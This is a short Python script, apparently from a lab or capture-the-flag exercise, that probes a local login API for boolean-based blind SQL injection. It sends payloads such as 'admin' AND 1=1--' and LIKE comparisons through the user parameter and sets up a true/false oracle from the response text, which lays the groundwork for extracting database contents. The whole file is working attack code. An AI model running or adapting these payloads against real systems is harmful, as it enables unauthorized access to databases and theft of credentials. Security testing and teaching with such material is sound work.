import urllib.request
import urllib.parse

def test_user(payload):
    url = "http://127.0.0.1:26787/api/login?user=" + urllib.parse.quote(payload) + "&name=test"
    try:
        with urllib.request.urlopen(url, timeout=5) as r:
            data = r.read().decode()
            return data
    except:
        return None

def is_true(payload):
    r = test_user(payload)
    if r is None:
        return False
    # True condition: returns just "Invalid username or password for user 'admin'"
    # False condition: returns the raw injected SQL in the message
    # Look for AND/OR in the output as sign of false condition
    return "' AND" not in r and "' OR" not in r

# Test 1: confirm boolean oracle
p1 = "admin' AND 1=1--"
p2 = "admin' AND 1=2--"
print("Test 1 - AND 1=1:", repr(test_user(p1)))
print("Test 2 - AND 1=2:", repr(test_user(p2)))

print("is_true(AND 1=1):", is_true(p1))
print("is_true(AND 1=2):", is_true(p2))

# Test with basic LIKE
p3 = "admin' AND 'a' LIKE 'a--"
p4 = "admin' AND 'a' LIKE 'b--"
print("\nLIKE a:", repr(test_user(p3)))
print("LIKE b:", repr(test_user(p4)))
print("is_true(LIKE a):", is_true(p3))
print("is_true(LIKE b):", is_true(p4))

